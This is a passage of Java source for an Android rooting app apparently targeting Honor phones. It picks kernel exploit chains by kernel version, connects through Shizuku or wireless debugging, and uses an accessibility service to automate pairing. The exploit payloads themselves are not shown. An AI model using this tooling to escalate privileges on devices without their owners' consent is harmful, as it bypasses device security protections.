                    // mDNS discovery instead of cycling the switch.
                    if (!connectDiscoveryRunning && armedAtMs > 0
                            && System.currentTimeMillis() - armedAtMs > 8000L
                            && nowE - lastA11yMdnsFallbackElapsed > 15000L) {
                        lastA11yMdnsFallbackElapsed = nowE;
                        append("[*] 无障碍暂未读到端口，改用 mDNS 搜索连接服务…\n");
                        connectDiscoveryRounds = 0;
                        beginConnectDiscovery();
                    }
                    if (nowE - lastA11yReopenElapsed > 8000L && a11yReopenCount < 3) {
                        lastA11yReopenElapsed = nowE;
                        a11yReopenCount++;
                        append("[*] 正在打开无线调试页面以便无障碍读取连接端口…\n");
                        openDeveloperOptions();
                    }
                }
            }
            ui.postDelayed(this, 2000L);
        }
    };
    private View statusProgressFill, statusProgressRest;
    private LinearLayout successHero;
    private TextView quickModelRate;
    private TextView managerSummary, payloadValue, vulnValue, modeValue, chainSupport, selinuxValue;
    private TextView chainTime;
    private TextView kernelValue, uptimeValue, bootloaderValue, rootStatusValue;
    private TextView quickModelValue;
    private TextView quickModelCaption;
    private LinearLayout quickModelCard, quickManagerCard;
    private LinearLayout adaptProgressBox;
    private ProgressBar adaptProgressBar;
    private TextView adaptProgressPercent;
    private volatile boolean genProgressStop;
    private TextView managerPill, managerStatusView, managerActionView;
    private LinearLayout infoExtra;
    private TextView infoToggle;
    private boolean infoExpanded;
    private LinearLayout chainKernelList;
    private TextView settingsLogPath;
    private String targetModelName = "荣耀 WIN";
    private String targetModelCode = "AAP-AN00";
    private String targetKernelShort = "g142";
    private String targetKernelRelease = REL;
    private static String generatedAdaptKernel = "";
    private static String generatedAdaptDir = "";
    private final java.util.Map<String, int[]> repoRootRate =
            new java.util.concurrent.ConcurrentHashMap<>();
    private boolean repoRateFetching;
    private long repoRateLastFetch;
    private static String bootSlotSuffixCache;
    private LinearLayout managerList, channelList, chainList;
    private String vulnerabilityViewChain = null;
    private final List<ManagerInfo> managers = new ArrayList<>();
    private int selectedManager = -1;
    private String selectedChain = CHAIN_99491;
    private Button runBtn, checkBtn, permBtn, cleanBtn;
    private WifiManager.MulticastLock multicastLock;
    private boolean pendingStartPair;
    private Shizuku.OnRequestPermissionResultListener shizukuPermissionListener;
    private String pendingPowerCmd, pendingPowerTitle;
    private volatile boolean rootProbeRunning;
    private long lastRootProbeTime;
    private long lastLocalAdbProbeTime;
    private NsdManager nsdManager;
    private NsdManager.DiscoveryListener pairDiscovery;
    private Runnable pairDiscoveryTimeout;
    private boolean pairDiscoveryRunning;
    private NsdManager.DiscoveryListener connectDiscovery;
    private int connectDiscoveryGeneration;
    private int connectDiscoveryRounds;
    private Runnable connectDiscoveryTimeout;
    private boolean connectDiscoveryRunning;
    private long lastAutoConnectPairTime;
    private long lastPairResultTime;
    private Dialog execDialog;
    private FrameLayout execOverlay;
    private View execCard;
    private ScrollView execScroll;
    private TextView execLog, execTitle, execStatus;
    private final List<TextView> execStepViews = new ArrayList<>();
    private int execStepIndex = 0;
    private boolean execExpanded;
    private Button execExpandBtn;
    private final Handler ui = new Handler(Looper.getMainLooper());
    private final Runnable uptimeTicker = new Runnable() {
        public void run() {
            if (!resumed) return;
            if (uptimeValue != null) {
                long up = SystemClock.elapsedRealtime() / 1000;
                String text = formatUptimeHuman(up);
                if (isHonor90GtBestUptime(up)) {
                    text += tr(" · 这个时间最合适", " · this is the ideal time");
                }
                uptimeValue.setText(text);
            }
            ui.postDelayed(this, 1000L);
        }
    };
    private final StringBuilder buf = new StringBuilder();
    private static boolean englishUi;
    private static boolean lightTheme;

    private static String tr(String zh, String en) {
        return englishUi ? en : zh;
    }

    private void applyPalette() {
        SharedPreferences pref = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        englishUi = pref.getBoolean("ui_english", false);
        lightTheme = pref.getBoolean("ui_light", false);
        if (lightTheme) {
            C_BG = Color.parseColor("#F4F2ED");
            C_BG_TOP = Color.parseColor("#FBFAF7");
            C_CARD = Color.parseColor("#FFFFFF");
            C_CARD_TOP = Color.parseColor("#FFFFFF");
            C_CARD_BOTTOM = Color.parseColor("#F9F7F2");
            C_STROKE = Color.parseColor("#E2DED4");
            C_TEXT = Color.parseColor("#1D2328");
            C_MUTED = Color.parseColor("#6B757F");
            C_ACCENT = Color.parseColor("#2F7C5D");
            C_ACCENT_DIM = Color.parseColor("#D6E7DC");
            C_ACCENT_FG = Color.parseColor("#FFFFFF");
            C_WARN = Color.parseColor("#9A6510");
            C_RED = Color.parseColor("#B23A3A");
            C_BTN = Color.parseColor("#EDF0F2");
            C_ROW = Color.parseColor("#F1F3F5");
            C_ROW_CURRENT = Color.parseColor("#E3F1E9");
            C_BTN_DISABLED = Color.parseColor("#DFE4E8");
            C_BTN_PRESSED = Color.parseColor("#E2E8ED");
            C_ACCENT_DISABLED = Color.parseColor("#B9C9BF");
            C_ACCENT_PRESSED = Color.parseColor("#286A4F");
            C_HERO_BG_TOP = Color.parseColor("#E7F7ED");
            C_HERO_BG_BOTTOM = Color.parseColor("#CFF0DD");
            C_HERO_STROKE = Color.parseColor("#B4DDC3");
            C_HERO_TEXT = Color.parseColor("#0D3823");
            C_HERO_MUTED = Color.parseColor("#4D6F5B");
            C_HERO_BADGE = Color.parseColor("#2E8B57");
            C_HERO_BADGE_FG = Color.parseColor("#FFFFFF");
            C_HERO_STATE_BG = Color.parseColor("#F7DDE2");
            C_HERO_STATE_TEXT = Color.parseColor("#8F2F40");
            C_HERO_CHECK = Color.parseColor("#268453");
        } else {
            C_BG = Color.parseColor("#090B0D");
            C_BG_TOP = Color.parseColor("#0C1013");
            C_CARD = Color.parseColor("#101316");
            C_CARD_TOP = Color.parseColor("#12171A");
            C_CARD_BOTTOM = Color.parseColor("#0E1215");
            C_STROKE = Color.parseColor("#1E252B");
            C_TEXT = Color.parseColor("#ECF0F2");
            C_MUTED = Color.parseColor("#7E8993");
            C_ACCENT = Color.parseColor("#A8D5BA");
            C_ACCENT_DIM = Color.parseColor("#2A4035");
            C_ACCENT_FG = Color.parseColor("#090B0D");
            C_WARN = Color.parseColor("#D8B36C");
            C_RED = Color.parseColor("#D88F8F");
            C_BTN = Color.parseColor("#171C20");
            C_ROW = Color.parseColor("#0D1013");
            C_ROW_CURRENT = Color.parseColor("#15211A");
            C_BTN_DISABLED = Color.parseColor("#111518");
            C_BTN_PRESSED = Color.parseColor("#20272D");
            C_ACCENT_DISABLED = Color.parseColor("#3B4F43");
            C_ACCENT_PRESSED = Color.parseColor("#93C3A8");
            C_HERO_BG_TOP = Color.parseColor("#173D29");
            C_HERO_BG_BOTTOM = Color.parseColor("#0A1F15");
            C_HERO_STROKE = Color.parseColor("#2A5B3E");
            C_HERO_TEXT = Color.parseColor("#F2FAF5");
            C_HERO_MUTED = Color.parseColor("#9CBCA9");
            C_HERO_BADGE = Color.parseColor("#62E28F");
            C_HERO_BADGE_FG = Color.parseColor("#052112");
            C_HERO_STATE_BG = Color.parseColor("#4A1F2A");
            C_HERO_STATE_TEXT = Color.parseColor("#F1B7C0");
            C_HERO_CHECK = Color.parseColor("#62E28F");
        }
    }

    @Override
    protected void onCreate(Bundle b) {
        boolean lightPref = getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getBoolean("ui_light", false);
        setTheme(lightPref
                ? android.R.style.Theme_Material_Light_NoActionBar
                : android.R.style.Theme_Material_NoActionBar);
        super.onCreate(b);
        applyPalette();
        Shell.init(this);
        registerWifiNetworkMonitor();
        Shell.setMode(getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getInt("channel", Shell.MODE_SHIZUKU));
        selectedChain = getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getString("chain", CHAIN_99491);
        if (!CHAIN_53361.equals(selectedChain) && !CHAIN_98260.equals(selectedChain)
                && !CHAIN_143204.equals(selectedChain)
                && !CHAIN_43499.equals(selectedChain)) {
            selectedChain = CHAIN_99491;
        }
        loadTargetSelection();
        if (honeyLabelForKernel(currentKernel()) != null
                && !currentKernel().equals(targetKernelRelease)) {
            setTargetToCurrentKernel();
        }
        loadGeneratedAdaptCache();
        if (!supportsKernel(selectedChain, currentKernel())) {
            String bootPreferred = preferredChainForKernel(currentKernel());
            if (bootPreferred != null) {
                selectedChain = bootPreferred;
                getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                        .putString("chain", selectedChain).apply();
            }
        }
        SharedPreferences bootPrefs = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (bootPrefs.getInt("adb_cleanup_v13", 0) < 1) {
            // Remove stale test pairing endpoints left by the development harness.
            bootPrefs.edit()
                    .remove("adb_host")
                    .remove("adb_pair_port")
                    .remove("adb_connect_port")
                    .remove("pair_result_ok")
                    .remove("pair_result_error")
                    .remove("pair_result_time")
                    .putInt("adb_cleanup_v13", 1)
                    .apply();
            PairNotifier.cancelAll(this);
        }
        if (bootPrefs.contains("github_token") || bootPrefs.contains("cloud_device_id")) {
            bootPrefs.edit()
                    .remove("github_token")
                    .remove("cloud_device_id")
                    .apply();
        }
        PairNotifier.ensureChannel(this);
        lastPairResultTime = bootPrefs.getLong("pair_result_seen_time", 0);
        loadManagers();
        buildUi();
        refreshRootStatsCard();
        refreshDeviceStatuses();
        shizukuPermissionListener = new Shizuku.OnRequestPermissionResultListener() {
            public void onRequestPermissionResult(final int requestCode,
                                                  final int grantResult) {
                if (requestCode != REQ) return;
                ui.post(new Runnable() {
                    public void run() {
                        boolean granted = grantResult == PackageManager.PERMISSION_GRANTED;
                        append((granted
                                ? "[*] Shizuku 授权已允许\n"
                                : "[-] Shizuku 授权被拒绝\n"));
                        refreshShizukuPermissionStatus();
                        if (granted && pendingPowerCmd != null) {
                            final String cmd = pendingPowerCmd;
                            final String title = pendingPowerTitle;
                            pendingPowerCmd = null;
                            pendingPowerTitle = null;
                            executePowerAction(cmd, title);
                        } else {
                            pendingPowerCmd = null;
                            pendingPowerTitle = null;
                        }
                    }
                });
            }
        };
        new Thread(new Runnable() {
            public void run() {
                try {
                    Shizuku.addRequestPermissionResultListener(shizukuPermissionListener);
                } catch (Throwable ignored) {}
            }
        }).start();
        String kernel = currentKernel();
        if (Shell.isAdb()) {
            if (LocalAdb.isConnected()) {
                setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            } else {
                setStatus("状态：无线调试未连接，请先配对/连接", "#D8B36C");
            }
        } else if (Shell.isUsb()) {
            setStatus("状态：USB 调试：复制电脑命令并在电脑终端运行", "#D8B36C");
        } else if (preferredChainForKernel(kernel) != null) {
            setStatus("状态：内核已匹配 " + kernelVersionForRelease(kernel)
                    + "，等待检查 Shizuku", "#D8B36C");
        } else {
            setStatus("状态：当前内核未匹配内置载荷", "#D88F8F");
        }
        append("提示：Shizuku 或无线调试通道任选其一；重启后请至少等待 5 分钟再提权。\n");
        probeRootState();
        refreshSelinuxStatus();
        refreshDeviceStatuses();
    }

    @Override
    protected void onResume() {
        super.onResume();
        resumed = true;
        if (!managers.isEmpty()) refreshInstalledManagers();
        refreshRemoteRootRate();
        a11yReopenCount = 0;
        lastA11yReopenElapsed = SystemClock.elapsedRealtime();
        syncA11yLogs();
        onWifiNetworkMaybeChanged(true);
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        long t = sp.getLong("pair_result_time", 0);
        if (t > lastPairResultTime) {
            lastPairResultTime = t;
            boolean ok = sp.getBoolean("pair_result_ok", false);
            String err = sp.getString("pair_result_error", "");
            if (ok) {
                sp.edit().putLong("pair_last_success_time", t).apply();
                stopPairDiscovery();
                append("[*] 无线调试配对成功\n");
                setStatus("状态：配对成功，请点「连接无线调试」", "#A8D5BA");
                Toast.makeText(MainActivity.this,
                        "配对成功，无需再次配对；请等待连接或使用无线调试连接端口",
                        Toast.LENGTH_LONG).show();
            } else {
                long lastSuccess = sp.getLong("pair_last_success_time", 0);
                boolean midFlow = sp.getBoolean("pair_auto_armed", false)
                        || sp.getBoolean("connect_port_auto_armed", false);
                if (lastSuccess > 0 && (t <= lastSuccess
                        || System.currentTimeMillis() - lastSuccess < 10 * 60 * 1000L)) {
                    append("[*] 忽略过期的配对失败结果（本次开机已配对成功）\n");
                } else if (midFlow) {
                    append("[*] 一键配对仍在进行，忽略中间失败结果\n");
                } else {
                    append("[-] 无线调试配对失败"
                            + (err == null || err.isEmpty() ? "" : ": " + err) + "\n");
                    setStatus("状态：配对失败，请重试", "#D88F8F");
                }
            }
            sp.edit().putLong("pair_result_seen_time", t).apply();
        }
        maybeAutoConnectAfterPair();
        if (Shell.getMode() == Shell.MODE_SHIZUKU && channelStatus != null
                && channelStatus.getText().toString().contains("等待 Shizuku 授权弹窗")) {
            refreshShizukuPermissionStatus();
        }
        probeRootState();
        refreshSelinuxStatus();
        loadManagers();
        refreshManagerRows();
        maybeShowPairPrompt();
        maybeResumeOneClickAfterAccessibility();
        refreshIfWirelessAutoConnected();
        // Do NOT reset wirelessStatusAnnounced here: every onResume (screen
        // on/off, switching apps, the accessibility service bringing the app
        // to front) would append "[+] 无线调试已连接" again, spamming the log
        // during a 6-minute root run. The flag is reset only when a real
        // disconnect is detected.
        ui.postDelayed(wirelessStatusPoller, 1500L);
        ui.postDelayed(new Runnable() {
            public void run() {
                refreshIfWirelessAutoConnected();
            }
        }, 1500L);
        ui.postDelayed(new Runnable() {
            public void run() {
                refreshIfWirelessAutoConnected();
            }
        }, 5000L);
        ui.removeCallbacks(uptimeTicker);
        ui.post(uptimeTicker);
    }

    private void refreshIfWirelessAutoConnected() {
        if (Shell.isAdb() && LocalAdb.isConnected()) {
            stopConnectDiscovery();
            stopPairDiscovery();
            if (!wirelessStatusAnnounced) {
                wirelessStatusAnnounced = true;
                append("[+] 无线调试已连接\n");
            }
            // Do not overwrite the status while a root run is in progress.
            if (runBtn == null || runBtn.isEnabled()) {
                setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            }
        }
    }

    @Override
    protected void onPause() {
        super.onPause();
        resumed = false;
        ui.removeCallbacks(uptimeTicker);
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        ui.post(new Runnable() {
            public void run() {
                maybeShowPairPrompt();
            }
        });
    }

    private void maybeShowPairPrompt() {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (!sp.getBoolean("pair_prompt_pending", false)) return;
        // The one-tap automated flow owns pairing while armed; do not steal
        // focus with the manual dialog mid-flow.
        if (sp.getBoolean("pair_auto_armed", false)
                || sp.getBoolean("connect_port_auto_armed", false)
                || sp.getBoolean("pair_manual_nav", false)) return;
        sp.edit().putBoolean("pair_prompt_pending", false).apply();
        showPairDialog();
    }

    private boolean isPairingAccessibilityEnabled() {
        // Only the AccessibilityManager list (actually bound services) is
        // reliable on MagicOS: the settings string keeps listing a service
        // that "restricted settings" block after an app update.
        return isPairingA11yBound();
    }

    private void maybeResumeOneClickAfterAccessibility() {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (!sp.getBoolean("pair_auto_enable_pending", false)) return;
        if (!isPairingAccessibilityEnabled()) return;
        sp.edit().putBoolean("pair_auto_enable_pending", false).apply();
        startOneClickPairing();
    }

    @Override
    protected void onDestroy() {
        unregisterWifiNetworkMonitor();
        stopPairDiscovery();
        stopConnectDiscovery();
        try {
            if (shizukuPermissionListener != null) {
                Shizuku.removeRequestPermissionResultListener(shizukuPermissionListener);
            }
        } catch (Throwable ignored) {}
        if (execDialog != null) {
            try { execDialog.dismiss(); } catch (Throwable ignored) {}
            cleanupExecDialog();
        }
        super.onDestroy();
    }

    private void loadManagers() {
        managers.clear();
        for (String[] c : MANAGER_CANDIDATES) {
            boolean installed = false;
            String version = "";
            int versionCode = 0;
            try {
                PackageInfo pi = getPackageManager().getPackageInfo(c[1], 0);
                installed = true;
                version = pi.versionName;
                versionCode = pi.versionCode;
            } catch (Throwable ignored) {
                // Kept in the list as "未安装" so supported managers stay visible.
            }
            ManagerInfo mi = new ManagerInfo(c[0], c[1], c[2], version, installed, c[3]);
            mi.versionCode = versionCode;
            managers.add(mi);
        }
        selectedManager = -1;
        String saved = getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getString("manager", "");
        for (int i = 0; i < managers.size(); i++) {
            if (managers.get(i).pkg.equals(saved)) {
                selectedManager = i;
                break;
            }
        }
        if (honeyLabelForKernel(currentKernel()) != null) {
            for (int i = 0; i < managers.size(); i++) {
                if (managers.get(i).installed
                        && SUKISU_NOVA_PKG.equals(managers.get(i).pkg)) {
                    selectedManager = i;
                    getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                            .putString("manager", SUKISU_NOVA_PKG).apply();
                    break;
                }
            }
        }
        if (selectedManager < 0) {
            for (int i = 0; i < managers.size(); i++) {
                if (managers.get(i).installed) {
                    selectedManager = i;
                    break;
                }
            }
        }
        if (selectedManager < 0 && !managers.isEmpty()) {
            selectedManager = 0;
        }
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density + 0.5f);
    }

    private static String currentKernel() {
        try {
            StructUtsname u = Os.uname();
            if (u.release != null && u.release.length() > 0) return u.release;
        } catch (Throwable ignored) {}
        return System.getProperty("os.version", "unknown");
    }

    private static String currentBootSlotSuffix() {
        if (bootSlotSuffixCache != null) return bootSlotSuffixCache;
        String value = "";
        Process p = null;
        BufferedReader r = null;
        try {
            p = new ProcessBuilder("/system/bin/getprop", "ro.boot.slot_suffix")
                    .redirectErrorStream(true).start();
            r = new BufferedReader(new InputStreamReader(p.getInputStream(), "UTF-8"));
            String line = r.readLine();
            if (line != null) value = line.trim();
            p.waitFor(2, TimeUnit.SECONDS);
        } catch (Throwable ignored) {
        } finally {
            try { if (r != null) r.close(); } catch (Throwable ignored) {}
            try { if (p != null) p.destroy(); } catch (Throwable ignored) {}
        }
        if (!"_a".equals(value) && !"_b".equals(value)) value = "";
        bootSlotSuffixCache = value;
        return value;
    }

    private String currentBootSlotLabel() {
        String suffix = currentBootSlotSuffix();
        if ("_a".equals(suffix)) return "A";
        if ("_b".equals(suffix)) return "B";
        return "";
    }

    private String bootSlotValue() {
        String slot = currentBootSlotLabel();
        if (slot.isEmpty()) {
            return tr("未知（非 A/B 或读取失败）", "Unknown (non-A/B or unreadable)");
        }
        return tr(slot + " 槽", "Slot " + slot);
    }

    private static String deviceName() {
        return Build.MANUFACTURER + " " + Build.MODEL;
    }

    private static String kernelReleaseForShort(String shortCode) {
        for (String[] k : KERNELS) {
            if (k[0].contains("-" + shortCode)) return k[0];
        }
        return "";
    }

    private static String kernelVersionForRelease(String release) {
        if (release == null) return "";
        int dash = release.indexOf('-');
        return dash > 0 ? release.substring(0, dash) : release;
    }

    private static int compareKernelVersionDesc(String a, String b) {
        String va = kernelVersionForRelease(a), vb = kernelVersionForRelease(b);
        String[] pa = va.split("\\."), pb = vb.split("\\.");
        int n = Math.max(pa.length, pb.length);
        for (int i = 0; i < n; i++) {
            int ia = 0, ib = 0;
            try { if (i < pa.length) ia = Integer.parseInt(pa[i]); } catch (Throwable ignored) {}
            try { if (i < pb.length) ib = Integer.parseInt(pb[i]); } catch (Throwable ignored) {}
            if (ia != ib) return ia > ib ? -1 : 1;
        }
        return vb.compareTo(va);
    }

    private static List<String[]> kernelsSortedDesc() {
        List<String[]> list = new ArrayList<>();
        for (String[] k : KERNELS) list.add(k);
        java.util.Collections.sort(list, new java.util.Comparator<String[]>() {
            public int compare(String[] x, String[] y) {
                return compareKernelVersionDesc(x[0], y[0]);
            }
        });
        return list;
    }


    private void loadTargetSelection() {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        String savedName = sp.getString("target_model_name", null);
        String savedCode = sp.getString("target_model_code", null);
        String savedShort = sp.getString("target_kernel_short", null);
        String savedRelease = sp.getString("target_kernel_release", null);
        if (savedName != null && savedCode != null && savedShort != null
                && savedRelease != null && !savedRelease.isEmpty()) {
            targetModelName = savedName;
            targetModelCode = savedCode;
            targetKernelShort = savedShort;
            targetKernelRelease = savedRelease;
            return;
        }
        String actual = currentKernel();
        for (String[] r : MODEL_VERSIONS) {
            if (!r[1].equals(Build.MODEL)) continue;
            String release = kernelReleaseForShort(r[2]);
            if (actual.equals(release)) {
                targetModelName = r[0];
                targetModelCode = r[1];
                targetKernelShort = r[2];
                targetKernelRelease = release;
                return;
            }
        }
        targetModelName = tr("当前设备", "Current device");
        targetModelCode = Build.MODEL;
        targetKernelShort = "—";
        targetKernelRelease = actual;
    }

    private void saveTargetSelection() {
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putString("target_model_name", targetModelName)
                .putString("target_model_code", targetModelCode)
                .putString("target_kernel_short", targetKernelShort)
                .putString("target_kernel_release", targetKernelRelease)
                .apply();
    }

    private void loadGeneratedAdaptCache() {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        String k = sp.getString("generated_adapt_kernel", "");
        String d = sp.getString("generated_adapt_dir", "");
        if (!k.isEmpty() && !d.isEmpty()) {
            generatedAdaptKernel = k;
            generatedAdaptDir = d;
        }
        // If the current kernel has generated files, make the target selection
        // point at the running kernel so the normal 99491 flow can use them.
         if (generatedAdaptKernel.equals(currentKernel())
                && !generatedAdaptDir.isEmpty()
                && (!targetKernelRelease.equals(currentKernel())
                    || "当前设备".equals(targetModelName)
                    || "Current device".equals(targetModelName))) {
            setTargetToCurrentKernel();
        }
    }

    private void setTargetToCurrentKernel() {
        String actual = currentKernel();
        for (String[] r : MODEL_VERSIONS) {
            if (!r[1].equals(Build.MODEL)) continue;
            String release = kernelReleaseForShort(r[2]);
            if (actual.equals(release)) {
                targetModelName = r[0];
                targetModelCode = r[1];
                targetKernelShort = r[2];
                targetKernelRelease = actual;
                saveTargetSelection();
                return;
            }
        }
        targetModelName = tr("当前设备", "Current device");
        targetModelCode = Build.MODEL;
        targetKernelShort = "—";
        targetKernelRelease = actual;
        saveTargetSelection();
    }

    private void rememberGeneratedAdapt(String kernel, String dir) {
        generatedAdaptKernel = kernel;
        generatedAdaptDir = dir;
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putString("generated_adapt_kernel", kernel)
                .putString("generated_adapt_dir", dir)
                .apply();
        if (kernel.equals(currentKernel())) {
            setTargetToCurrentKernel();
        }
    }

    private GradientDrawable rounded(int color, int strokeColor) {
        return rounded(color, strokeColor, 16);
    }

    private GradientDrawable rounded(int color, int strokeColor, int radiusDp) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(color);
        g.setCornerRadius(dp(radiusDp));
        if (strokeColor != 0) g.setStroke(dp(1), strokeColor);
        return g;
    }

    private GradientDrawable cardBackground() {
        GradientDrawable g = new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{C_CARD_TOP, C_CARD_BOTTOM});
        g.setCornerRadius(dp(22));
        g.setStroke(dp(1), C_STROKE);
        return g;
    }

    private Drawable buttonBackground(int bg) {
        StateListDrawable states = new StateListDrawable();
        states.addState(new int[]{-android.R.attr.state_enabled},
                rounded(bg == C_ACCENT
                                ? C_ACCENT_DISABLED : C_BTN_DISABLED,
                        0, 15));
        int pressed = (bg == C_ACCENT)
                ? C_ACCENT_PRESSED : C_BTN_PRESSED;
        states.addState(new int[]{android.R.attr.state_pressed},
                rounded(pressed, 0, 15));
        states.addState(new int[0],
                rounded(bg, bg == C_ACCENT ? 0 : C_STROKE, 15));
        return states;
    }

    private GradientDrawable circleButtonBackground(int color) {
        GradientDrawable g = new GradientDrawable();
        g.setShape(GradientDrawable.OVAL);
        g.setColor(color);
        g.setStroke(dp(1), C_STROKE);
        return g;
    }

    private Drawable iconButtonBackground() {
        StateListDrawable states = new StateListDrawable();
        states.addState(new int[]{-android.R.attr.state_enabled},
                circleButtonBackground(C_BTN_DISABLED));
        states.addState(new int[]{android.R.attr.state_pressed},
                circleButtonBackground(C_BTN_PRESSED));
        states.addState(new int[0], circleButtonBackground(C_BTN));
        return states;
    }

    private Button makeIconButton(String text) {
        Button b = new Button(this);
        b.setText(text);
        b.setAllCaps(false);
        b.setTextColor(C_TEXT);
        b.setTextSize(18);
        b.setGravity(Gravity.CENTER);
        b.setPadding(0, 0, 0, 0);
        b.setMinWidth(0);
        b.setMinHeight(0);
        b.setIncludeFontPadding(false);
        b.setStateListAnimator(null);
        b.setBackground(iconButtonBackground());
        return b;
    }

    private GradientDrawable dotIndicator(int color) {
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.OVAL);
        d.setColor(color);
        return d;
    }

    private LinearLayout addCard(LinearLayout parent) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(cardBackground());
        int p = dp(18);
        card.setPadding(p, p, p, p);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(14);
        parent.addView(card, lp);
        return card;
    }

    private void addSection(LinearLayout card, String text) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        View bar = new View(this);
        bar.setBackground(rounded(C_ACCENT, 0, 2));
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(dp(14), dp(2));
        blp.rightMargin = dp(8);
        row.addView(bar, blp);
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextColor(C_MUTED);
        t.setTextSize(12);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setLetterSpacing(0.08f);
        row.addView(t);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(2);
        rlp.bottomMargin = dp(10);
        card.addView(row, rlp);
    }

    private void addNote(LinearLayout card, String text) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextColor(C_MUTED);
        t.setTextSize(12);
        t.setLineSpacing(0f, 1.25f);
        t.setPadding(0, dp(2), 0, dp(4));
        card.addView(t);
    }

    private TextView addPair(LinearLayout card, String key, String value, int valueColor) {
        TextView k = new TextView(this);
        k.setText(key);
        k.setTextColor(C_MUTED);
        k.setTextSize(10);
        k.setLetterSpacing(0.06f);
        k.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        k.setPadding(0, dp(5), 0, 0);
        card.addView(k);
        TextView v = new TextView(this);
        v.setText(value);
        v.setTextColor(valueColor);
        v.setTextSize(13);
        v.setTypeface(Typeface.MONOSPACE);
        v.setPadding(0, 0, 0, dp(2));
        card.addView(v);
        return v;
    }

    private void addVulnHeading(LinearLayout card, String text) {
        TextView heading = new TextView(this);
        heading.setText(text);
        heading.setTextColor(C_MUTED);
        heading.setTextSize(10);
        heading.setLetterSpacing(0.06f);
        heading.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        heading.setPadding(0, dp(7), 0, 0);
        card.addView(heading);
    }

    private void addVulnLine(LinearLayout card, String text, int color) {
        TextView value = new TextView(this);
        value.setText(text);
        value.setTextColor(color);
        value.setTextSize(13);
        value.setTypeface(Typeface.MONOSPACE);
        value.setPadding(0, dp(1), 0, dp(2));
        card.addView(value);
    }

    private void addInfoDivider(LinearLayout card) {
        View line = new View(this);
        line.setBackgroundColor(C_STROKE);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
        lp.leftMargin = dp(16);
        lp.rightMargin = dp(16);
        card.addView(line, lp);
    }

    private TextView addInfoRow(LinearLayout card, String iconName, String label,
                                String value, int valueColor, boolean dividerBefore) {
        if (dividerBefore) addInfoDivider(card);
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(16), dp(13), dp(16), dp(13));

        LinearLayout iconBox = new LinearLayout(this);
        iconBox.setGravity(Gravity.CENTER);
        iconBox.setBackground(rounded(C_ROW_CURRENT, C_STROKE, 12));
        int iconId = getResources().getIdentifier(
                iconName, "drawable", getPackageName());
        if (iconId != 0) {
            ImageView icon = new ImageView(this);
            icon.setImageResource(iconId);
            icon.setColorFilter(C_TEXT);
            iconBox.addView(icon, new LinearLayout.LayoutParams(dp(23), dp(23)));
        }
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(dp(40), dp(40));
        ilp.rightMargin = dp(13);
        row.addView(iconBox, ilp);

        LinearLayout textCol = new LinearLayout(this);
        textCol.setOrientation(LinearLayout.VERTICAL);
        textCol.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView labelView = new TextView(this);
        labelView.setText(label);
        labelView.setTextColor(C_MUTED);
        labelView.setTextSize(10);
        labelView.setLetterSpacing(0.06f);
        labelView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        textCol.addView(labelView);
        TextView valueView = new TextView(this);
        valueView.setText(value);
        valueView.setTextColor(valueColor);
        valueView.setTextSize(13);
        valueView.setLineSpacing(0f, 1.15f);
        valueView.setPadding(0, dp(3), 0, 0);
        textCol.addView(valueView);
        row.addView(textCol);
        card.addView(row);
        return valueView;
    }

    private static String systemProperty(String name) {
        Process p = null;
        BufferedReader r = null;
        try {
            p = new ProcessBuilder("/system/bin/getprop", name)
                    .redirectErrorStream(true).start();
            r = new BufferedReader(new InputStreamReader(p.getInputStream(), "UTF-8"));
            String line = r.readLine();
            p.waitFor(2, TimeUnit.SECONDS);
            return line == null ? "" : line.trim();
        } catch (Throwable ignored) {
            return "";
        } finally {
            try { if (r != null) r.close(); } catch (Throwable ignored) {}
